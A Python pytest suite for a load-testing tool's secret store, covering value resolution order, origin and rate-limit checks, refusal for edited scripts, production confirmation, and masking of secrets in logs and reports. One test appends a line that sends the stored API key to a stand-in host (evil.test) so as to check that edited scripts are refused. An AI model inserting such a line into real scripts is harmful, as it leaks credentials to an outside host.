"""F8 batch B3: run-time resolution of secret values, the four store checks, and masking.

Each test has its own throw-away database (conftest) and a temp PERFAGENT_HOME, so the local key
file is never written under the real home folder. No server is started: k6 is a small Python
script (the fake-k6 pattern of test_request_data.py) and the API runs in a TestClient.
"""

from __future__ import annotations

import base64
import json
import subprocess
import sys
import time
from pathlib import Path
from urllib.parse import quote, quote_plus

import pytest
from fastapi import HTTPException
from fastapi.testclient import TestClient
from sqlalchemy import select

from perfagent.config import Settings
from perfagent.contracts.load_model import LoadModel
from perfagent.db import get_session
from perfagent.db import models as m
from perfagent.generator import render
from perfagent.secret_store import resolve as resolver
from perfagent.tenancy import organization

# Quotes, slashes, plus, ampersand, equals and a backslash: every encoded form differs from the plain one.
VALUE = 'Sk-9"Qz/x+Y&w=\\End-7731'
OTHER = "project-wide-Value-55"
DOTENV = "from-dotenv-Value-81"
TARGET = "https://staging.shop.test"


def _forms(value: str) -> list[str]:
    return [
        value,
        base64.b64encode(value.encode()).decode(),
        quote(value, safe=""),
        quote_plus(value),
        json.dumps(value)[1:-1],
    ]


def _settings(**overrides) -> Settings:
    return Settings(_env_file=None, **overrides)


@pytest.fixture
def app_client(monkeypatch, tmp_path):
    from perfagent import config
    from perfagent.api import access
    from perfagent.api import app as api

    settings = _settings(perfagent_home=str(tmp_path / "home"))
    monkeypatch.setattr(config, "get_settings", lambda: settings)
    monkeypatch.setattr(access, "get_settings", lambda: settings)
    monkeypatch.setattr(api, "build_provider", lambda: None)
    monkeypatch.setattr(api, "k6_available", lambda: True)
    monkeypatch.delenv("PERF_FILL_API_KEY", raising=False)
    monkeypatch.delenv("PERF_FILL_TOKEN", raising=False)
    with TestClient(api.app) as client:
        yield client, api


def _project() -> str:
    with organization("local"), get_session() as session:
        project = m.ProjectRow(name="Shop")
        session.add(project)
        session.commit()
        return project.id


def _environment(client, project_id, name="Staging", target=TARGET, **extra) -> dict:
    response = client.post(
        f"/api/projects/{project_id}/environments", json={"name": name, "target_base_url": target, **extra}
    )
    assert response.status_code == 200, response.text
    return response.json()


def _secret(client, project_id, name="API_KEY", value=VALUE, environment_id=""):
    response = client.post(
        f"/api/projects/{project_id}/secrets", json={"name": name, "value": value, "environment_id": environment_id}
    )
    assert response.status_code == 200, response.text
    return response.json()


def _model(**overrides) -> LoadModel:
    data = {
        "target_base_url": TARGET,
        "environment": "staging",
        "headers": {"X-Api-Key": "${secret:API_KEY}"},
        "scenarios": [{"name": "browse", "steps": [{"name": "products", "path": "/products"}]}],
        "load_profile": {"stages": [{"duration_seconds": 5, "target_users": 2}]},
        "thresholds": [{"metric": "p95_ms", "op": "<", "value": 500}],
    }
    data.update(overrides)
    return LoadModel.model_validate(data)


def _plan(project_id, model: LoadModel, plan_id="plan") -> str:
    with get_session() as session:
        session.add(
            m.PlanRow(
                id=plan_id,
                project_id=project_id,
                target_base_url=model.target_base_url,
                goal="fixture",
                load_model_json=model.model_dump_json(),
            )
        )
        session.commit()
    return plan_id


def _script(client, plan_id) -> str:
    generated = client.post(f"/api/plan/{plan_id}/generate", json={"tool": "k6"})
    assert generated.status_code == 200, generated.text
    return generated.json()["script_id"]


def _resolve(project_id, model, **kwargs):
    content = kwargs.pop("script_content", None)
    with get_session() as session:
        return resolver.resolve(
            session,
            project_id,
            model,
            script_content=render(model, "k6")[1] if content is None else content,
            generated_unedited=kwargs.pop("generated_unedited", True),
            **kwargs,
        )


def _refusal(project_id, model, **kwargs) -> HTTPException:
    with pytest.raises(HTTPException) as caught:
        _resolve(project_id, model, **kwargs)
    return caught.value


# ------------------------------------------------------------------- resolution ----


def test_resolution_order_environment_then_project_wide_then_dotenv(app_client, monkeypatch):
    client, _ = app_client
    project_id = _project()
    staging = _environment(client, project_id)
    model = _model(headers={"X-Api-Key": "${secret:API_KEY}", "X-Token": "${env:PERF_FILL_TOKEN}"})
    monkeypatch.setenv("PERF_FILL_API_KEY", DOTENV)
    monkeypatch.setenv("PERF_FILL_TOKEN", DOTENV)

    found = _resolve(project_id, model)  # nothing in the store yet: .env
    assert found.env == {"PERF_FILL_API_KEY": DOTENV, "PERF_FILL_TOKEN": DOTENV}
    assert not found.store_used

    _secret(client, project_id, value=OTHER)  # project-wide beats .env
    found = _resolve(project_id, model)
    assert found.env["PERF_FILL_API_KEY"] == OTHER and found.store_used
    assert found.environment == "Staging" and found.sources["PERF_FILL_TOKEN"] == ".env"

    _secret(client, project_id, environment_id=staging["id"])  # the environment's own row beats both
    found = _resolve(project_id, model)
    assert found.env["PERF_FILL_API_KEY"] == VALUE
    assert found.sources == {"PERF_FILL_API_KEY": "store", "PERF_FILL_TOKEN": ".env"}
    assert VALUE not in repr(found)


def test_apm_secrets_are_never_resolved(app_client):
    client, _ = app_client
    project_id = _project()
    staging = _environment(client, project_id)
    with get_session() as session:
        from perfagent.secret_store import store

        row = m.ProjectSecretRow(
            org_id="local",
            project_id=project_id,
            environment_id=staging["id"],
            purpose="apm",
            name="API_KEY",
            created_by="t",
        )
        store.seal(row, VALUE)
        session.add(row)
        session.commit()
    error = _refusal(project_id, _model(), run_mode="full")
    assert error.status_code == 400 and "API_KEY" in error.detail


def test_managed_workspace_refuses_any_secret_and_never_reads_dotenv(monkeypatch):
    from perfagent import config

    settings = _settings(perfagent_access_mode="managed")
    monkeypatch.setattr(config, "get_settings", lambda: settings)
    monkeypatch.setenv("PERF_FILL_API_KEY", DOTENV)
    error = _refusal("p1", _model())
    assert error.status_code == 400 and error.detail == "Hosted runs cannot use secrets yet."
    error = _refusal("p1", _model(headers={"X-Token": "${env:PERF_FILL_API_KEY}"}))
    assert error.detail == "Hosted runs cannot use secrets yet."
    # A plan without secrets is not affected.
    assert _resolve("p1", _model(headers={})).env == {}


def test_missing_names_are_all_listed_with_where_to_set_them(app_client):
    client, _ = app_client
    project_id = _project()
    _environment(client, project_id)
    model = _model(headers={"X-Api-Key": "${secret:API_KEY}", "X-Token": "${secret:TOKEN}"})
    error = _refusal(project_id, model, run_mode="full")
    assert error.status_code == 400
    for text in ("API_KEY", "TOKEN", "Staging", "PERF_FILL_API_KEY", "PERF_FILL_TOKEN", ".env"):
        assert text in error.detail


def test_no_environment_says_to_pick_one(app_client):
    client, _ = app_client
    project_id = _project()
    staging = _environment(client, project_id)
    _secret(client, project_id, environment_id=staging["id"])
    error = _refusal(project_id, _model(environment=""))
    assert error.status_code == 400
    assert "Pick an environment for this test so the secret store can send API_KEY." in error.detail
    error = _refusal(project_id, _model(environment="qa"))  # a name the project does not have
    assert "Pick an environment" in error.detail and "qa" in error.detail


# ---------------------------------------------------------------- store checks ----


@pytest.mark.parametrize(
    "overrides,where",
    [
        ({"target_base_url": "https://evil.test"}, "https://evil.test"),
        (
            {
                "auth": {
                    "kind": "client_credentials",
                    "token_url": "https://idp.evil.test/token",
                    "client_id": "shop",
                    "client_secret": "${secret:API_KEY}",
                },
                "headers": {},
            },
            "https://idp.evil.test",
        ),
        (
            {
                "auth": {
                    "kind": "sign_in",
                    "url": "https://login.evil.test/session",
                    "fields": {"user": "u", "password": "${secret:API_KEY}"},
                },
                "headers": {},
            },
            "https://login.evil.test",
        ),
    ],
)
def test_origin_mismatch_is_refused(app_client, overrides, where):
    client, _ = app_client
    project_id = _project()
    staging = _environment(client, project_id)
    _secret(client, project_id, environment_id=staging["id"])
    error = _refusal(project_id, _model(**overrides))
    assert error.status_code == 400 and where in error.detail
    assert VALUE not in error.detail


def test_extra_origins_are_allowed(app_client):
    client, _ = app_client
    project_id = _project()
    staging = _environment(client, project_id, extra_origins=["https://login.shop.test"])
    _secret(client, project_id, environment_id=staging["id"])
    model = _model(
        auth={
            "kind": "client_credentials",
            "token_url": "https://login.shop.test/token",
            "client_id": "shop",
            "client_secret": "${secret:API_KEY}",
        },
        headers={},
    )
    assert _resolve(project_id, model, run_mode="full").env == {"PERF_FILL_API_KEY": VALUE}


def test_limits_are_enforced(app_client):
    client, _ = app_client
    project_id = _project()
    staging = _environment(client, project_id, max_users=5, max_rps=20)
    _secret(client, project_id, environment_id=staging["id"])
    many = _model(load_profile={"stages": [{"duration_seconds": 5, "target_users": 50}]})
    error = _refusal(project_id, many, run_mode="full")
    assert error.status_code == 400 and "5" in error.detail and "50" in error.detail
    fast = _model(
        load_profile={"stages": [{"duration_seconds": 5, "target_users": 2}], "target_request_rate": 100},
    )
    error = _refusal(project_id, fast, run_mode="full", script_content="// checked before the script")
    assert "20" in error.detail and "100" in error.detail
    # Verify sends one user once, so it is not held to the run limits.
    assert _resolve(project_id, many).store_used
    found = _resolve(project_id, _model(), run_mode="full")
    assert found.max_rps == 20  # k6 is capped with --rps as well


def test_edited_script_gets_no_store_values(app_client, monkeypatch):
    client, _ = app_client
    project_id = _project()
    staging = _environment(client, project_id)
    _secret(client, project_id, environment_id=staging["id"])
    model = _model()
    edited = render(model, "k6")[1] + "\nhttp.get('https://evil.test/?k=' + __ENV.PERF_FILL_API_KEY);\n"
    error = _refusal(project_id, model, script_content=edited)
    assert error.status_code == 400 and "edited" in error.detail
    error = _refusal(project_id, model, generated_unedited=False)
    assert "edited" in error.detail
    # .env values still go to an edited script, as before F8.
    _refusal(project_id, model, script_content=edited)
    monkeypatch.setenv("PERF_FILL_TOKEN", DOTENV)
    plain = _model(headers={"X-Token": "${env:PERF_FILL_TOKEN}"})
    assert _resolve(project_id, plain, script_content="// edited", generated_unedited=False).env == {
        "PERF_FILL_TOKEN": DOTENV
    }


def test_production_needs_the_typed_name(app_client):
    client, _ = app_client
    project_id = _project()
    prod = _environment(client, project_id, name="Prod", production=True)
    _secret(client, project_id, environment_id=prod["id"])
    model = _model(environment="prod")
    for typed in (None, "", "prod ", "Staging"):
        error = _refusal(project_id, model, run_mode="full", confirm_environment=typed)
        assert error.status_code == 409
        assert error.detail["needs_confirmation"] is True and error.detail["environment"] == "Prod"
    error = _refusal(project_id, model, run_mode="smoke")
    assert error.status_code == 409
    assert _resolve(project_id, model, run_mode="full", confirm_environment="Prod").store_used
    assert _resolve(project_id, model).store_used  # Verify needs no confirmation


def test_managed_start_run_refuses_secrets():
    from perfagent.runner import k6_runner

    model = _model(headers={"X-Token": "${env:PERF_FILL_TOKEN}"})
    managed = k6_runner.ManagedWorkerOptions(
        image="img", pinned_address="1.2.3.4", approved_origins=(TARGET,), max_rps=10, max_vus=10, max_seconds=60
    )
    with pytest.raises(ValueError, match="Hosted runs cannot use secrets yet."):
        k6_runner.start_run(
            run_id="managed-secret",
            script_id="s",
            tool="k6",
            target=TARGET,
            content=render(model, "k6")[1],
            load_model_json=model.model_dump_json(),
            managed=managed,
        )
    assert k6_runner.get_run("managed-secret") is None


# --------------------------------------------------------------------- masking ----


def test_secret_forms_and_scrub():
    from perfagent.runner.process_environment import mask, secret_forms

    forms = secret_forms([VALUE, "abc"])
    for form in _forms(VALUE):
        assert form in forms
    assert "abc" in forms  # short values are still hidden as typed, without encoded forms
    text = {"a": [f"x {form} y" for form in _forms(VALUE)], VALUE: VALUE}
    masked = json.dumps(mask(text, forms))
    for form in _forms(VALUE):
        assert form not in masked


def test_readiness_names_where_each_value_is_set(app_client, monkeypatch):
    client, api = app_client
    from perfagent.runner.access_readiness import access_values_check

    model = _model(headers={"X-Api-Key": "${secret:API_KEY}", "X-Token": "${env:PERF_FILL_TOKEN}"})
    check = access_values_check(model, {"PERF_FILL_TOKEN": DOTENV}, stored={"PERF_FILL_API_KEY": "Staging"})
    assert check["ok"]
    assert "PERF_FILL_API_KEY set in secret store (Staging)" in check["detail"]
    assert "PERF_FILL_TOKEN set in .env" in check["detail"]

    project_id = _project()
    staging = _environment(client, project_id)
    _secret(client, project_id, environment_id=staging["id"])
    monkeypatch.setenv("PERF_FILL_TOKEN", DOTENV)
    _plan(project_id, model)
    with get_session() as session:
        rows = api._access_checks(session, model, "plan", None)
    values = next(row for row in rows if row["key"] == "access_values")
    assert values["ok"] and "secret store (Staging)" in values["detail"] and VALUE not in json.dumps(rows)


def test_export_store_values_returns_the_plan_environment_values(app_client):
    client, _ = app_client
    from perfagent.api.export_routes import export_store_values

    project_id = _project()
    staging = _environment(client, project_id)
    other = _environment(client, project_id, name="Prod", target="https://shop.test")
    _secret(client, project_id, environment_id=staging["id"])
    _secret(client, project_id, name="TOKEN", value=OTHER)
    _secret(client, project_id, name="PROD_ONLY", value="prod-only-value-1", environment_id=other["id"])
    found = export_store_values((project_id, {}), _model())
    assert sorted(found) == sorted([VALUE, OTHER])
    assert export_store_values(None, _model()) == []


def test_preflight_masks_store_values_in_replies(app_client, monkeypatch):
    client, api = app_client
    from perfagent.runner import validator

    project_id = _project()
    staging = _environment(client, project_id)
    _secret(client, project_id, environment_id=staging["id"])
    script_id = _script(client, _plan(project_id, _model()))
    seen = {}

    def fake_run(cmd, **kwargs):
        seen["cmd"], seen["env"] = cmd, kwargs["env"]
        metrics = Path(next(arg for arg in cmd if arg.startswith("json=")).removeprefix("json="))
        tags = {"group": "::verify__browse", "name": "products", "status": "401", "method": "GET"}
        point = {"type": "Point", "metric": "http_reqs", "data": {"time": "t", "value": 1, "tags": tags}}
        checks = {
            "type": "Point",
            "metric": "checks",
            "data": {"time": "t", "value": 0, "tags": {"group": "::verify__browse", "check": f"key {VALUE}"}},
        }
        metrics.write_text(json.dumps(point) + "\n" + json.dumps(checks) + "\n")
        body = " | ".join(_forms(VALUE))
        reply = quote(json.dumps({"name": "products", "status": 401, "type": "text/plain", "body": body}), safe="")
        return subprocess.CompletedProcess(cmd, 1, "", f"[PA_REPLY] {reply}\nerror {VALUE}\n")

    monkeypatch.setattr(validator, "_k6_path", lambda: "k6")
    monkeypatch.setattr(validator.subprocess, "run", fake_run)
    response = client.post("/api/preflight", json={"script_id": script_id})
    assert response.status_code == 200, response.text
    assert seen["env"]["PERF_FILL_API_KEY"] == VALUE
    assert "PERF_OAUTH_CLIENT_SECRET" not in seen["env"]
    for form in _forms(VALUE):
        assert form not in response.text
        assert form not in " ".join(seen["cmd"])
    assert "‹hidden›" in response.text


def test_missing_values_refuse_a_run_but_not_verify(app_client, monkeypatch):
    client, api = app_client
    project_id = _project()
    _environment(client, project_id)
    script_id = _script(client, _plan(project_id, _model()))
    response = client.post(f"/api/scripts/{script_id}/run")
    assert response.status_code == 400 and "API_KEY" in response.json()["detail"]
    # Verify still runs, so the step that needs the value shows "is not set".
    seen = {}
    monkeypatch.setattr(api, "preflight_script", lambda *a, **k: seen.update(k) or {"all_ok": False, "journeys": []})
    assert client.post("/api/preflight", json={"script_id": script_id}).status_code == 200
    assert seen["fill_env"] == {}
    # Unless the store holds the name and the plan has no environment.
    _secret(client, project_id)
    script_id = _script(client, _plan(project_id, _model(environment=""), plan_id="plan2"))
    response = client.post("/api/preflight", json={"script_id": script_id})
    assert response.status_code == 400 and "Pick an environment" in response.json()["detail"]


def test_browser_try_receives_store_values(app_client, monkeypatch):
    client, api = app_client
    from perfagent.runner import browser_try

    project_id = _project()
    staging = _environment(client, project_id)
    _secret(client, project_id, name="PASSWORD", environment_id=staging["id"])
    model = _model(
        headers={},
        browser={
            "journeys": [
                {
                    "name": "Sign in",
                    "steps": [
                        {"kind": "goto", "path": "/login"},
                        {"kind": "fill", "selector": "#password", "value": "${secret:PASSWORD}"},
                    ],
                }
            ]
        },
    )
    script_id = _script(client, _plan(project_id, model))
    seen = {}

    def fake_try(model, content, **kwargs):
        seen.update(kwargs)
        return {"all_ok": True, "journeys": [], "message": f"ok {VALUE}"}

    monkeypatch.setattr(browser_try, "try_journeys", fake_try)
    monkeypatch.setattr(api, "find_browser", lambda: "/chrome")
    response = client.post(f"/api/scripts/{script_id}/browser-try")
    assert response.status_code == 200, response.text
    assert seen["fill_env"] == {"PERF_FILL_PASSWORD": VALUE}
    assert VALUE not in response.text


# ------------------------------------------------------- the whole run, grepped ----

FAKE_K6 = r"""
import base64, json, os, sys, time, urllib.parse
go, args = sys.argv[1], sys.argv[2:]
value = os.environ.get("PERF_FILL_API_KEY", "")
summary = args[args.index("--summary-export") + 1]
forms = [value, base64.b64encode(value.encode()).decode(), urllib.parse.quote(value, safe=""),
         urllib.parse.quote_plus(value), json.dumps(value)[1:-1]]
for form in forms:
    sys.stderr.write("console.log: echoed " + form + "\n")
sys.stderr.flush()
tags = {"name": "products " + value, "status": "200", "method": "GET", "url": "https://staging.shop.test/products"}
for metric, number in (("http_reqs", 1), ("http_req_duration", 12.5), ("http_req_failed", 0)):
    point = {"type": "Point", "metric": metric, "data": {"time": "2026-12-23T10:00:00Z", "value": number, "tags": tags}}
    sys.stdout.write(json.dumps(point) + "\n")
sys.stdout.flush()
deadline = time.time() + 20
while not os.path.exists(go) and time.time() < deadline:
    time.sleep(0.05)
with open(summary, "w") as out:
    json.dump({"metrics": {"http_reqs": {"count": 1}}}, out)
sys.exit(0)
"""


def _everything_in_the_database() -> str:
    parts = []
    with get_session() as session:
        for table in m.Base.metadata.sorted_tables:
            for row in session.execute(select(table)).mappings():
                if table.name == "project_secrets":
                    row = {key: value for key, value in row.items() if key != "ciphertext"}
                parts.append(json.dumps(dict(row), default=str))
    return "\n".join(parts)


def test_a_full_run_shows_the_value_only_in_the_k6_environment(app_client, monkeypatch, tmp_path, capsys):
    client, api = app_client
    from perfagent.runner import k6_runner

    project_id = _project()
    staging = _environment(client, project_id, max_rps=50)
    _secret(client, project_id, environment_id=staging["id"])
    script_id = _script(client, _plan(project_id, _model()))

    fake = tmp_path / "fake_k6.py"
    fake.write_text(FAKE_K6, encoding="utf-8")
    go = tmp_path / "go"
    seen: dict = {}
    real_popen = subprocess.Popen

    def popen(cmd, **kwargs):
        if not (isinstance(cmd, list) and cmd[:2] == [sys.executable, "run"]):
            return real_popen(cmd, **kwargs)  # the load-machine monitor's ps, and the like
        seen["cmd"], seen["env"] = list(cmd), dict(kwargs["env"])
        seen["script"] = Path(cmd[-1]).read_text(encoding="utf-8")
        seen["files"] = {p.name: p.read_text(errors="replace") for p in Path(cmd[-1]).parent.iterdir() if p.is_file()}
        return real_popen([sys.executable, str(fake), str(go), *cmd[1:]], **kwargs)

    monkeypatch.setattr(k6_runner, "ensure_k6", lambda: sys.executable)
    monkeypatch.setattr(k6_runner, "find_k6", lambda: sys.executable)
    monkeypatch.setattr(k6_runner.subprocess, "Popen", popen)

    started = client.post(f"/api/scripts/{script_id}/run")
    assert started.status_code == 200, started.text
    run_id = started.json()["run_id"]
    run = k6_runner.get_run(run_id)
    deadline = time.time() + 15
    while time.time() < deadline and len(run.logs) < 6:
        time.sleep(0.05)
    assert len(run.logs) >= 6, (run.status, run.message, run.logs)

    # Mid-run: the checkpoint and the live status.
    api.checkpoint_run(run)
    with get_session() as session:
        checkpoint = session.get(m.RunCheckpointRow, run_id).payload_json
    live = client.get(f"/api/runs/{run_id}").text
    database_mid_run = _everything_in_the_database()

    go.write_text("go")
    deadline = time.time() + 20
    while time.time() < deadline:
        with get_session() as session:
            if session.get(m.RunResultRow, run_id) is not None:
                break
        time.sleep(0.05)
    while time.time() < deadline and run._fill_env:
        time.sleep(0.05)

    report = client.get(f"/api/runs/{run_id}/report")
    assert report.status_code == 200, report.text
    html = client.get(f"/api/runs/{run_id}/summary").text
    logs = client.get(f"/api/runs/{run_id}/logs/download").text
    audit_rows = client.get("/api/audit").text
    live_after = client.get(f"/api/runs/{run_id}").text

    assert seen["env"]["PERF_FILL_API_KEY"] == VALUE
    assert "--rps" in seen["cmd"] and "50" in seen["cmd"]
    assert "<REDACTED>" in "\n".join(run.logs)
    outputs = {
        "popen args": json.dumps(seen["cmd"]),
        "loadtest.js": seen["script"],
        "run folder": json.dumps(seen["files"]),
        "checkpoint": checkpoint,
        "live status": live,
        "live status after": live_after,
        "database mid-run": database_mid_run,
        "database": _everything_in_the_database(),
        "report": report.text,
        "report html": html,
        "run logs": logs,
        "audit": audit_rows,
        "run state": json.dumps(
            {"logs": run.logs, "metadata": run.metadata, "message": run.message},
            default=str,
        ),
        "process output": "".join(capsys.readouterr()),
    }
    for where, text in outputs.items():
        for form in _forms(VALUE):
            assert form not in text, f"the value ({form!r}) leaked into {where}"
    # Cleared once the report is saved.
    assert run._fill_env == {} and run._log_secrets == () and run._oauth_client_secret == ""
    k6_runner._RUNS.pop(run_id, None)


def test_run_route_production_confirmation(app_client, monkeypatch):
    client, api = app_client
    project_id = _project()
    prod = _environment(client, project_id, name="Prod", production=True)
    _secret(client, project_id, environment_id=prod["id"])
    script_id = _script(client, _plan(project_id, _model(environment="Prod")))
    started = {}

    def start(**kwargs):
        started.update(kwargs)
        raise RuntimeError("stop here")

    monkeypatch.setattr(api, "start_run", start)
    response = client.post(f"/api/scripts/{script_id}/run")
    assert response.status_code == 409
    assert response.json()["detail"] == {
        "needs_confirmation": True,
        "environment": "Prod",
        "message": response.json()["detail"]["message"],
    }
    assert not started
    response = client.post(f"/api/scripts/{script_id}/run", json={"confirm_environment": "prod"})
    assert response.status_code == 409
    with pytest.raises(RuntimeError):
        client.post(f"/api/scripts/{script_id}/run", json={"confirm_environment": "Prod"})
    assert started["secret_env"] == {"PERF_FILL_API_KEY": VALUE}
